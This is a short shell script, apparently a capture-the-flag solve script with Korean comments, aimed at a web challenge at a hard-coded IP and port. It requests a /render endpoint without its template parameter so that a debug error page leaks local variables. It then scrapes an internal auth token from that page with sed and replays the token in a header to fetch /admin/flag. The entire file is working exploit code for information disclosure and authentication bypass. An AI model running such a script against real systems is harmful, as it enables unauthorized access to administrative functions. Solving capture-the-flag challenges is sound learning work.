#!/bin/sh
# usage: ./solve.sh http://HOST:PORT
B=${1:-http://54.180.3.100:32510}
# 1) /render 에서 tpl 매개변수를 빼면 디버그 500 페이지가 지역 변수를 그대로 노출한다.
TOKEN=$(curl -sS "$B/render?name=x" | sed -n "s/.*internal_auth_token = '\([^']*\)'.*/\1/p")
echo "leaked token: $TOKEN"
# 2) 유출된 토큰으로 관리자 엔드포인트 호출
curl -sS -H "X-Internal-Auth: $TOKEN" "$B/admin/flag"
